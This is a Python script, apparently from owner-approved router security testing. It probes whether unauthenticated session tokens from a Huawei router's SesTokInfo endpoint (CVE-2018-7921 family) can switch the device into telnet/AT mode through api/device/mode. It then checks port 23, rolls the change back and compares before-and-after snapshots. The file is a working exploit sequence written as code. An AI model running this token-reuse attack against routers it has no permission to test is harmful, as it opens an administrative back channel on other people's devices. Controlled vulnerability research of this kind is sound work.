#!/usr/bin/env python3
"""Phase 1b controlled token-only POST probe (owner-approved).

Tests whether the unauthenticated SesTokInfo tokens (CVE-2018-7921 family)
are accepted by a single state-changing endpoint, api/device/mode, to enable
telnet/AT mode. Checks TCP port 23 by connect-only (no data sent), rolls back
with mode 0 when needed, and compares small authenticated snapshots before and
after. Raw responses stay under gitignored recon/private/phase1b/.
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import socket
import time
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

import requests
from huawei_lte_api.Connection import Connection

ROOT = Path(__file__).resolve().parents[2]
OUT_DIR = ROOT / "recon" / "private" / "phase1b"
RAW_DIR = OUT_DIR / "raw"
ENV_FILE = ROOT / "secrets" / "router.env"

TARGET_ENDPOINTS = ("api/device/mode",)
MODE_ENABLE_BODY = b"<request><mode>2</mode></request>"
MODE_DISABLE_BODY = b"<request><mode>0</mode></request>"
SNAPSHOT_ENDPOINTS = (
    "api/device/information",
    "api/device/basic_information",
    "api/monitoring/status",
)


def load_env() -> dict[str, str]:
    env = dict(os.environ)
    for line in ENV_FILE.read_text().splitlines():
        line = line.strip()
        if line and not line.startswith("#") and "=" in line:
            key, value = line.split("=", 1)
            env.setdefault(key.strip(), value.strip())
    return env


def slug(path: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", path.strip("/"))


def extract_tokens(text: str) -> tuple[str, str]:
    ses_match = re.search(r"<SesInfo>([^<]+)</SesInfo>", text)
    tok_match = re.search(r"<TokInfo>([^<]+)</TokInfo>", text)
    if not (ses_match and tok_match):
        raise ValueError("SesTokInfo response missing SesInfo/TokInfo")
    ses = ses_match.group(1)
    session_id = ses.split("=", 1)[1] if ses.startswith("SessionID=") else ses
    return session_id, tok_match.group(1)


def fetch_token_session(session: requests.Session, base: str) -> dict[str, str]:
    resp = session.get(
        f"{base}/api/webserver/SesTokInfo",
        timeout=30,
        allow_redirects=False,
    )
    resp.raise_for_status()
    session_id, token = extract_tokens(resp.text)
    session.headers.update(
        {
            "Cookie": f"SessionID={session_id}",
            "__RequestVerificationToken": token,
            "X-Requested-With": "XMLHttpRequest",
        }
    )
    return {"ses": session_id, "token": token}


def response_shape(body: bytes, content_type: str) -> str:
    if not body:
        return "empty"
    stripped = body.lstrip()
    if b"<html" in stripped[:200].lower():
        return "html"
    if stripped.startswith(b"<?xml") or stripped.startswith(b"<response") or stripped.startswith(b"<error"):
        return "xml"
    if stripped[:1] in (b"{", b"["):
        return "json"
    if "application/json" in content_type.lower():
        return "json"
    if "xml" in content_type.lower():
        return "xml"
    return "text"


def error_code(body: bytes, shape: str) -> str:
    if shape == "xml":
        m = re.search(rb"<error>\s*(?:<code>([^<]*)</code>)?", body)
        if m:
            return m.group(1).decode(errors="ignore").strip() if m.group(1) else "xml_error"
    return ""


def post_token_only(
    session: requests.Session,
    base: str,
    path: str,
    body: bytes,
    label: str,
    raw_dir: Path,
) -> dict[str, Any]:
    if path not in TARGET_ENDPOINTS:
        raise ValueError(f"endpoint not allowlisted: {path}")
    headers = getattr(session, "headers", {})
    if not headers.get("Cookie") or not headers.get("__RequestVerificationToken"):
        raise ValueError("token-only session missing Cookie/__RequestVerificationToken")

    url = f"{base}/{path}"
    try:
        resp = session.post(
            url,
            data=body,
            headers={"Content-Type": "application/xml"},
            timeout=30,
            allow_redirects=False,
        )
        content = resp.content
        status = resp.status_code
        content_type = resp.headers.get("Content-Type", "")
        location = resp.headers.get("Location", "")
        error = ""
    except requests.RequestException as exc:
        content = b""
        status = 0
        content_type = ""
        location = ""
        error = type(exc).__name__

    shape = response_shape(content, content_type)
    api_error = error_code(content, shape)
    raw_dir.mkdir(parents=True, exist_ok=True)
    raw_path = raw_dir / f"{label}-{slug(path)}.bin"
    raw_path.write_bytes(content)
    try:
        raw_rel = str(raw_path.relative_to(ROOT))
    except ValueError:
        raw_rel = str(raw_path)
    return {
        "endpoint": path,
        "method": "POST",
        "label": label,
        "status": status,
        "content_type": content_type,
        "length": len(content),
        "response_shape": shape,
        "api_error": api_error,
        "body_sha256": hashlib.sha256(content).hexdigest(),
        "raw_file": raw_rel,
        "redirect_location": location if 300 <= status < 400 else "",
        "error": error,
    }


def should_rollback(mode2_result: dict[str, Any], port_open: bool) -> bool:
    if port_open:
        return True
    return (
        mode2_result.get("status") == 200
        and not mode2_result.get("api_error")
        and mode2_result.get("response_shape") in ("xml", "json", "empty")
    )


def port_open(host: str, port: int = 23, timeout: float = 2.0) -> bool:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.settimeout(timeout)
        return sock.connect_ex((host, port)) == 0


def take_auth_snapshot(env: dict[str, str]) -> dict[str, Any]:
    out: dict[str, Any] = {}
    http = requests.Session()
    with Connection(
        env["ROUTER_URL"],
        username=env["ROUTER_USER"],
        password=env["ROUTER_PASSWORD"],
        requests_session=http,
        timeout=30,
    ) as conn:
        for path in SNAPSHOT_ENDPOINTS:
            try:
                out[path] = {"ok": True, "value": conn.get(path)}
            except Exception as exc:  # noqa: BLE001 - report per-endpoint failure
                out[path] = {"ok": False, "error": f"{type(exc).__name__}: {exc}"}
    return out


def flatten(value: Any, prefix: str = "") -> dict[str, Any]:
    if isinstance(value, dict):
        result: dict[str, Any] = {}
        for key, item in value.items():
            child = f"{prefix}.{key}" if prefix else str(key)
            result.update(flatten(item, child))
        return result
    return {prefix: value}


def changed_fields(before: dict[str, Any], after: dict[str, Any]) -> list[str]:
    b = flatten(before)
    a = flatten(after)
    return sorted(key for key in set(b) | set(a) if b.get(key) != a.get(key))


def main() -> int:
    env = load_env()
    base = env["ROUTER_URL"].rstrip("/")
    host = urlparse(base).hostname or ""
    if not host:
        raise SystemExit("ROUTER_URL has no hostname")
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    RAW_DIR.mkdir(parents=True, exist_ok=True)

    pre_port_open = port_open(host, 23)
    pre_snapshot = take_auth_snapshot(env)

    enable_session = requests.Session()
    fetch_token_session(enable_session, base)
    mode2 = post_token_only(
        enable_session,
        base,
        "api/device/mode",
        MODE_ENABLE_BODY,
        "mode-enable",
        RAW_DIR,
    )

    time.sleep(1.0)
    post_enable_port_open = port_open(host, 23)
    rollback_needed = should_rollback(mode2, post_enable_port_open)

    mode0: dict[str, Any] | None = None
    if rollback_needed:
        disable_session = requests.Session()
        fetch_token_session(disable_session, base)
        mode0 = post_token_only(
            disable_session,
            base,
            "api/device/mode",
            MODE_DISABLE_BODY,
            "mode-disable",
            RAW_DIR,
        )
        time.sleep(1.0)

    final_port_open = port_open(host, 23)
    post_snapshot = take_auth_snapshot(env)
    changes: dict[str, list[str]] = {}
    for path in SNAPSHOT_ENDPOINTS:
        pre_entry = pre_snapshot.get(path, {})
        post_entry = post_snapshot.get(path, {})
        if pre_entry.get("ok") and post_entry.get("ok"):
            changed = changed_fields(pre_entry["value"], post_entry["value"])
            if changed:
                changes[path] = changed
        elif pre_entry.get("ok") != post_entry.get("ok"):
            changes[path] = ["availability_changed"]

    result = {
        "date": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "port_23": {
            "before": pre_port_open,
            "after_enable": post_enable_port_open,
            "after_rollback": final_port_open,
        },
        "mode_enable": mode2,
        "rollback_needed": rollback_needed,
        "mode_disable": mode0,
        "snapshot_changed_fields": changes,
        "snapshots": {"before": pre_snapshot, "after": post_snapshot},
    }
    out_file = OUT_DIR / "token-post.json"
    out_file.write_text(json.dumps(result, indent=2, ensure_ascii=False) + "\n")
    out_file.chmod(0o600)

    print(
        "port23 before=%s after_enable=%s after_rollback=%s"
        % (pre_port_open, post_enable_port_open, final_port_open)
    )
    print(
        "mode-enable status=%s shape=%s error=%s length=%s"
        % (mode2["status"], mode2["response_shape"], mode2["api_error"] or "-", mode2["length"])
    )
    print(f"rollback_needed={rollback_needed}")
    if mode0 is not None:
        print(
            "mode-disable status=%s shape=%s error=%s length=%s"
            % (mode0["status"], mode0["response_shape"], mode0["api_error"] or "-", mode0["length"])
        )
    print("changed_fields=%s" % (json.dumps(changes, sort_keys=True) if changes else "{}"))
    print(f"written: {out_file}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
